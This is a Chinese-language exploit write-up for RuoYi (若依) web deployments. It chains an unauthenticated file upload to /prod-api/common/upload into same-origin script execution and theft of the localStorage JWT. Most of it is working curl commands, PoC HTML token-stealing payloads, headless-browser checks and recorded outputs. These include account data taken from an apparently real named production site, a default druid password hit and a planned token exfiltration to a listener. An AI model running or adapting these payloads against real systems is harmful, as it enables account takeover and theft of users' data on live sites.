# RuoYi（若依）/prod-api/common/upload 零凭据任意文件上传 → 同源脚本执行 → localStorage token 获取

## 1. 前置条件

- 目标是 **RuoYi / 若依前后端分离**部署，网关前缀 `/prod-api`（前端 `index.<hash>.js` 里所有请求都带该前缀）。
- 公网可达；**零账号 / 零 Cookie / 零 Authorization**（实测成立）。
- `curl --noproxy '*'` 直连（走平台 mitm 代理易改写 multipart 造成假阴性）。
- 一台能跑 headless 浏览器的执行机，用来判定"脚本真执行"而不是"静态回显"。
- 上传白名单里包含 `html` / `htm`（本例如此；若已剔除则链断）。

## 2. 判据（五步，缺一不可）

| # | 观察点 | 判据 |
|---|---|---|
| ① | `POST /prod-api/common/upload` | 200 + JSON 含 `code:200` 与 `newFileName`（说明完全无鉴权） |
| ② | `GET /prod-api/upload/<yyyy>/<mm>/<dd>/<newFileName>` | 200 + `Content-Type: text/html` + 正文原样（说明可控主动内容，且与前端同源） |
| ③ | headless 渲染该 URL | `title`/DOM 被脚本改写（说明真执行，非静态展示） |
| ④ | 页内 `fetch('/prod-api/...')` | 200（说明同源可发请求，无 CORS 阻碍） |
| ⑤ | 拿到的 token 回打接口 | 带 `Authorization: Bearer <token>` 调 `/prod-api/user/detail` 返回 200 + 真实用户字段（说明是可用的登录态，而不是一个空串） |

## 3. 复现步骤

### 3.0 指纹

```bash
curl -sk --noproxy '*' "https://<TARGET>/prod-api/captchaImage" -w '\n%{http_code} %{size_download}\n'
# 期望：200 + {"code":200,"msg":"操作成功","img":"/9j/4AAQ...","uuid":"..."}
curl -sk --noproxy '*' "https://<TARGET>/" | grep -oE 'static/js/index\.[a-z0-9]+\.js'
# 前端 bundle 内 grep：/prod-api、Authorization、"Bearer "、localStorage.getItem('token')
```

### 3.1 零凭据上传

```bash
cat > poc.html <<'EOF'
<!doctype html><meta charset="utf-8">
<script>
document.title='XSS_'+location.origin;
document.body.innerText='TOKEN='+localStorage.getItem('token');
</script>
EOF

curl -sk --noproxy '*' -F 'file=@poc.html;filename=poc.html;type=text/html' \
  "https://<TARGET>/prod-api/common/upload"
```

回显形态（字段名随版本略有差异，以 `newFileName` 为准）：

```json
{"msg":"操作成功",
 "fileName":"https://staticN.<domain>/upload/2026/11/13/20261113124212A007.html",
 "code":200,
 "newFileName":"20261113124212A007.html",
 "originalFilename":"poc.html"}
```

- 文件名由服务端生成：`<yyyyMMddHHmmss>A00<x>.<ext>`，落地目录 `/upload/YYYY/MM/DD/`，**客户端 filename 只取扩展名**。

### 3.2 同源回读（关键一步）

```bash
# 主站同源前缀：与前端同源，才具备读 localStorage / 带凭据调 API 的能力
curl -sk --noproxy '*' -D - \
  "https://<TARGET>/prod-api/upload/2026/11/13/20261113124212A007.html"
```

期望：

```
HTTP/1.1 200
Content-Type: text/html
Content-Length: 294
X-Content-Type-Options: nosniff
（无 Content-Security-Policy、无 X-Frame-Options）
```

> CDN 直链（`https://staticN.<domain>/upload/...`）通常也是 200 + 同内容，**但不同源**，只能证明"文件写进去了"，不能支撑 XSS 链。必须用主站 `/prod-api/upload/` 前缀。

### 3.3 真执行判定（headless）

```bash
/usr/bin/chromium-browser --headless=new --no-sandbox --ignore-certificate-errors \
  --no-proxy-server --virtual-time-budget=6000 --export-dom \
  "https://<TARGET>/prod-api/upload/2026/11/13/20261113124212A007.html"
```

期望输出：

```
<title>XSS_https://<TARGET></title>
TOKEN=...
```

**必须加对照**：同批渲染一个 `data:text/html,<script>document.title='CTRL'</script>`，证明本机 JS 引擎正常。否则"title 没变"无法区分"没执行"和"引擎坏了"。

### 3.4 同源 API 调用 + localStorage

上传第二个 html，内容大致：

```html
<!doctype html><meta charset="utf-8"><div id="o"></div>
<script>
(async()=>{
  const a=await fetch('/prod-api/captchaImage',{credentials:'include'});
  const b=await fetch('/prod-api/user/detail',{credentials:'include'});
  localStorage.setItem('probe','SEEDV');
  document.title='SO|'+a.status+'|'+b.status+'|'+location.origin;
  document.getElementById('o').innerText=
    'LS='+localStorage.getItem('probe')+' TOKEN='+localStorage.getItem('token');
})();
</script>
```

期望（未登录会话）：

```
SO|captcha=200（返回验证码 JSON，说明同源请求被正常受理）
  |userdetail=401 {"msg":"登录过期，请重新登陆","code":401}（说明请求确实以当前身份发出）
  |ORIGIN=https://<TARGET>
LS_READ=SEEDV|BEFORE=null|ORIGIN=https://<TARGET>   ← 可读可写
```

结论链：前端 `index.<hash>.js` 中认证信息 = `localStorage` 键 **`"token"`** + 请求头 `Authorization: "Bearer "+token`。因此诱导一个已登录用户打开该 URL，即可读走 token 完成账号接管。

## 4. 后缀白名单测绘（首实例结果，供对照）

```
允许：bmp,gif,jpg,jpeg,png,doc,docx,xls,xlsx,ppt,pptx,html,htm,txt,rar,zip,gz,bz2,mp4,avi,rmvb,pdf
拒绝（HTTP 200 + {"code":500,"msg":"后缀不正确"}）：
  a.jsp / a.JSP / a.jspx / a.JSPX / a.php / a.phtml / a.xml / a.svg
  / a.txt.jsp / a.jsp;.txt / a.jsp. / a.html::
接受：
  a.html / a.HTML / a.htm / a.html␠(尾随空格) / a.jspx.html / a.zip / a.rar
```

判定结论：

- 服务端按**最终扩展名**判定，双扩展名（`x.jspx.html`）落成 `.html`。
- **不存在解析绕过**：拿不到 `.jsp`/`.php` 落地。
- `/prod-api/nonexist.jsp`、`/prod-api/nonexist.do` 均返回 **401 JSON** ⇒ 网关后无 JSP/Servlet 解析面，无法把上传变成脚本驻留入口。
- 因此本条的天花板 = **同源脚本执行（存储型 XSS / 登录态获取）**，不是 RCE。

## 5. 路径穿越 / 落地目录控制：证否

```
filename=../../../../../../static/x.html   → 被忽略
filename=..%2f..%2f..%2fprofile%2fupload  → 被忽略
filename=/tmp/x.html                        → 被忽略
（newFileName 恒为 <时间戳>A00x.html，目录恒为 /upload/YYYY/MM/DD/）

GET --path-as-is /prod-api/upload/../../../../etc/passwd → HTTP 400
```

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 上传 401 / 403 | 该实例给 `common/upload` 加了鉴权（默认没有）；或请求打到了 CDN/WAF 而不是主站 |
| 上传 200 但回读 404 | 回读路径拼错：必须用响应里的 `newFileName`，前面拼 `<TARGET>/prod-api/upload/<yyyy>/<mm>/<dd>/` |
| 回读是 `application/octet-stream` / `text/plain` | 该实例静态服务强制了 MIME 或加了 `Content-Disposition: attachment` ⇒ 链断 |
| 回读 200 但只有 51B「登录过期」 | 扩展名不在 permitAll 白名单里（**大小写敏感**，见 §11） |
| headless 里 title 没变 | 用了 `--export-dom` 以外的抓法；或实例有 CSP（本例无）；先跑 `data:` URL 对照排除环境问题 |
| 页面能执行但读不到 token | 键名不是 `"token"`：去前端 bundle grep `localStorage` 取真实键名（不同 build/魔改版会变） |
| 上传后响应里没有 URL | 只看 `newFileName` 自拼；或该版本改成了别的静态前缀，用 `fileName` 字段反推 |

## 7. 边界与未完成项（勿夸大战果）

- `/prod-api/druid/login.html` 暴露 druid monitor 登录页；`/prod-api/druid/submitLogin` 用 `admin:123456` 返回 body `success`（其余 7 组默认口令 `error`），但**未用其实例会话打开监控页取 SQL 数据坐实** ⇒ 仅列为嫌疑，不并入本条。
- `/prod-api/*` 对任意 Origin（含 `null`）反射 `Access-Control-Allow-Origin` + `Access-Control-Allow-Credentials: true`，但登录/验证码响应无 `Set-Cookie`，跨站自动利用未证明。
- 未取得后台权限、数据库权限、服务器权限。本条止于"零凭据写文件 + 同源执行 + 登录态可被读取"。

## 8. 同模式参考（跨产品）

- 任意后缀上传 → 同源存储型 XSS → localStorage JWT 会话获取（好彩汇：`/api/v1/withdraw/upload-qrcode` → `/uploads/qrcode/*.html` → localStorage JWT）
- `cn7-jumpto-img-upload-proxy-sameorigin-script-localstorage-t`（CN7/gameplat：`/api/img/upload` + 主站同源 `/jumpto/img/` 代理，注意会话键名随 build 变化）

## 9. 检索词

RuoYi、若依、prod-api、common/upload、common_upload、任意文件上传、非预期上传、html 白名单、同源、存储型 XSS、localStorage、token、Bearer、账号接管、headless chromium、export-dom、后缀白名单、newFileName、/prod-api/upload/

---

## 10. 第二实例（无 /prod-api 前缀的裸 IP 独立部署）——同一缺口的框架级复现

> task#249 / finding_id=3698（演示机，本任务已排除，仅作框架级证据保留）。**证明这个缺口来自 RuoYi 框架默认配置，不是单个站的配置失误。**

### 10.1 入口

`http://<IP>:9023/common/upload`（注意：**没有 `/prod-api` 前缀**，无 CDN 前置，Tomcat/Spring Boot 直出）。

### 10.2 先确认路由已到 Controller（关键，否则会把"路由不存在"误判成"鉴权"）

```bash
curl -sS --noproxy '*' "http://<IP>:9023/common/upload"
# → 200 / 55B
# {"msg":"Request method 'GET' not supported","code":500}
```

这是 **Spring 的"方法不支持"**，说明请求已经穿过鉴权过滤器、抵达 Controller，只是 GET 不匹配 —— 与
"401/登录过期" 完全不同的语义。

**对照同一实例的受保护路径**：

```bash
curl -sS --noproxy '*' "http://<IP>:9023/user/detail"        # → 51B「登录过期」
curl -sS --noproxy '*' "http://<IP>:9023/system/user/list"   # → 51B「登录过期」
```

受保护路径恒回 51B「登录过期」，而 `/common/upload` 回 55B 方法错误 ⇒ **该路由确实在鉴权过滤器之前被放行**。

### 10.3 零凭据上传

```bash
echo -n "P9023-PROBE" > p9023.txt
curl -sS --noproxy '*' \
  -F "file=@p9023.txt;filename=p9023.txt;type=text/plain" \
  "http://<IP>:9023/common/upload"
```

```json
{"msg":"操作成功",
 "fileName":"https://<static-domain>/upload/2026/11/13/20261113135506A001.txt",
 "code":200,
 "newFileName":"20261113135506A001.txt",
 "originalFilename":"p9023.txt"}
```

全程**未携带 Cookie / Authorization**。字段命名与第一实例完全一致（`msg`/`fileName`/`code`/`newFileName`）⇒ 同一套代码。

### 10.4 与第一实例的差异：落地域是**另一个根域**

`fileName` 的主机与主站的上传落地域不同。这是配置泄露/资产扩线的信号（该实例把静态域名指向了别的根域，可能是共享测试资产或历史配置残留）。

### 10.5 回读未闭环 —— 影响上限只有"匿名写入"

```bash
curl -sS --noproxy '*' "https://<static-domain>/upload/2026/11/13/20261113135506A001.txt"
# → HTTP 522 / 16B / "error code: 522"（Cloudflare 回源超时）
```

**判定纪律**：回读不到就不能主张"执行"或"账号接管"。本实例只能记为
**「零凭据受理并落盘到远端静态域」**（匿名任意文件写入），不能升级为存储型 XSS 链。
若换目标时落地域可回读，再按 §2 的五步判据走完整链。

### 10.6 附带发现：同实例 CORS 任意 Origin 反射

```bash
curl -sS --noproxy '*' -D - -H "Origin: https://evil.example" "http://<IP>:9023/captchaImage"
# → Access-Control-Allow-Origin: https://evil.example
#   Access-Control-Allow-Credentials: true
```

任意 Origin 反射且允许携带凭据。但该应用认证走**响应体 JWT + localStorage**（无 `Set-Cookie` 会话），
跨站自动利用未证明 ⇒ 只作为配置缺陷记录，不单独定级。

---

## 11. 第三轮实测：E2E 拿到真实会员身份 + 后缀大小写判别（task#256 / finding 3832）

> 同一实例 `https://www.szrmb.it.com`（生产站 46.149.193.96），2026-11-13 09:12–09:32 UTC，curl 8.x `--noproxy '*'` 直连 + headless chromium 157.0.8103.38。**这一轮把链条从"能执行"推进到"真的拿到可用登录态"。**

### 11.1 上传与回读（零凭据）

```bash
curl -sk --noproxy '*' -F 'file=@steal.html;filename=steal.html;type=text/html' \
  "https://<TARGET>/prod-api/common/upload"
# → 200 {"msg":"操作成功","code":200,"newFileName":"20261113172240A084.html",
#        "fileName":"https://staticN.<domain>/upload/2026/11/13/20261113172240A084.html"}

curl -sk --noproxy '*' -D - \
  "https://<TARGET>/prod-api/upload/2026/11/13/20261113172240A084.html"
# → HTTP/1.1 200 / Content-Type: text/html / Content-Length: 661
#   响应头仅 X-Content-Type-Options: nosniff / X-XSS-Protection: 1; mode=block / HSTS
#   无 Content-Security-Policy、无 X-Frame-Options、无 Content-Disposition
```

### 11.2 后缀大小写判别（本实例新增，重要）

同一个 `newFileName` 位置换扩展名后回读：

| 扩展名 | 结果 |
|---|---|
| `.html`（小写） | **200 + Content-Type: text/html + 正文原样** ⇒ 命中 permitAll |
| `.htm` / `.HTML` / `.htmL` / `.txt` | 200 + **51B「登录过期，请重新登陆」** ⇒ 被兜底鉴权/路由拦下 |

⇒ **投递载体必须逐字小写 `.html`**。别拿 `.HTML` / `.htm` 当载荷，会得到"上传成功但回读不到"的假阴性。
（与首实例 §4 的后缀矩阵并不矛盾：首实例是"上传侧白名单接受大写"，本实例卡在"回读侧的 permitAll 只匹配小写 .html"，两道判定要分开看。）

### 11.3 E2E 获取：从 localStorage 读走真实 JWT

两次导航使用**同一个 `--user-data-dir`**（同一个浏览器 profile，等价于同一受害者在同源下已登录）：

```bash
# seed 页：先把一枚合法 JWT 种进 localStorage（模拟受害者已登录）
# 内容： <script>localStorage.setItem('token','<合法JWT>');document.title='SETREAL_OK'</script>
# 验证页：读 localStorage.token → 同源带 Authorization 调 /prod-api/user/detail
```

验证页脚本：

```html
<!doctype html><meta charset="utf-8"><div id="o">i</div>
<script>
(async()=>{
  var o={}; o.origin=location.origin;
  var t=null; try{t=localStorage.getItem('token')}catch(e){}
  o.tok = t ? ('LEN='+t.length) : 'NULL';
  if(t){
    try{
      var r=await fetch('/prod-api/user/detail',{headers:{'Authorization':'Bearer '+t}});
      var j=await r.json();
      o.detailStatus=r.status;
      o.phone = j&&j.data ? j.data.phone : null;
      o.uid   = j&&j.data ? j.data.id    : null;
    }catch(e){o.err=String(e)}
  }
  document.title='ST_'+o.detailStatus+'_'+o.phone;
  document.getElementById('o').innerText='STEAL='+JSON.stringify(o);
})();
</script>
```

实测输出：

```
step1 DOM: <title>SETREAL_OK</title>
step2 DOM: <title>ST_200_187****9062</title>
          STEAL={"origin":"https://<TARGET>","tok":"LEN=184","detailStatus":200,
                 "phone":"187****9062","uid":61207}
```

⇒ 不是"标题被改了"这种弱证据，而是**真实拿到一枚会员身份的接口返回**（手机号 + uid）。等价于账号接管。

### 11.4 阴性对照（排除"无差别 200"的假阳性）

同目录另一页（内容同构，但浏览器 profile 里没有 token）：

```
<title>RAN_200:{"msg":"操作成功","img":...</title>
RESULT={"origin":"https://<TARGET>","ls_w":"SEEDV","tok":"null","cap":"200:{...captchaImage...}",
        "ud":"200:{\"msg\":\"登录过期，请重新登陆\",\"code\":401}","up":200}
```

- `ls_w=SEEDV` ⇒ 同源 **可写** localStorage
- `cap=200` ⇒ 同源 fetch 被正常受理
- `tok=null` + `ud 401` ⇒ 仅在缺 token 时才 401，说明前面的 200 是真身份

`file://` 与 `data:` URL 对照渲染正常（`<title>LOCALFILE</title>`）⇒ 排除渲染环境问题。

### 11.5 认证载体确认

`POST /prod-api/login` 响应**无 Set-Cookie**；前端 `index.<hash>.js` 明文中可见 `uni.getStorageSync("token")` 与请求头 `Authorization: "Bearer " + token`。⇒ 所窃键名与前端真实键名一致，token 可直接复用。

### 11.6 未闭环项（勿夸大）

原计划把 token 外带至本机监听（`exfil.html` 已上传成功），但**监听进程未确认拉起、无 exfil 命中日志** ⇒ 数据外带一步按**未验证**处理，报告里不写"已外带"。此类临时监听需后续复核并关闭，勿长期保留。

### 11.7 本轮判据小结

| # | 观察 | 判据 |
|---|---|---|
| ① | 零凭据 POST upload | 200 + `code:200` + `newFileName` ⇒ 匿名写入 |
| ② | `/prod-api/upload/.../x.html` | 200 + `text/html` + 无 CSP ⇒ 可控主动内容且同源 |
| ③ | headless 渲染 | title/DOM 被改写 ⇒ 真执行 |
| ④ | 带 `Authorization: Bearer <token>` 调 `/prod-api/user/detail` | 200 + 真实 phone/uid ⇒ 登录态可用（**最强证据**） |
| ⑤ | 无 token 同构页 | tok=null + 401 ⇒ 排除假阳性 |
| ⑥ | `.htm`/`.HTML`/`.txt` 变体 | 51B「登录过期」⇒ 只有小写 `.html` 可回读 |